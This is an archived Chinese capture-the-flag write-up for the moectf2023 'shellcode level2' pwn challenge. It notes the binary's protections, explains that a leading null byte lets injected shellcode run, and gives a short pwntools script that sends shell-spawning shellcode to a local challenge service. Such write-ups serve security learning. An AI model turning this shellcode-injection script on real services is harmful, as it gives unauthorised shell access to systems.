---
title: moectf2023 - shellcode level2
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2023/09/24/shellcode_level2
published_at: '2023-09-24'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- CTF
- pwn
- noob
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:05058c59e95e7bd6256699eda364094a28419368ab4446b1c5d49d0b97a4dbd2
---

> **原文标题**：moectf2023 - shellcode level2
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2023/09/24/shellcode_level2>
> **发布日期**：2023-09-24 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 文件分析

下载`shellcode_level2`, NX off, PIE on, Canary on, RELRO full
ghidra分析为64位程序

## 解题思路

该程序用gets读入100字节，shellcode随便打
程序运行一个变量+1对应的地址，且该变量首字节不为0则全部置0
即先放一个`\0`再放shellcode即可

## EXPLOIT

```iseeu
from pwn import *
shc = asm(shellcraft.amd64.linux.sh(), arch='amd64')
sh = remote("localhost", 45341)
sh.sendline(b'\0' + shc)
sh.interactive()
```

Done.
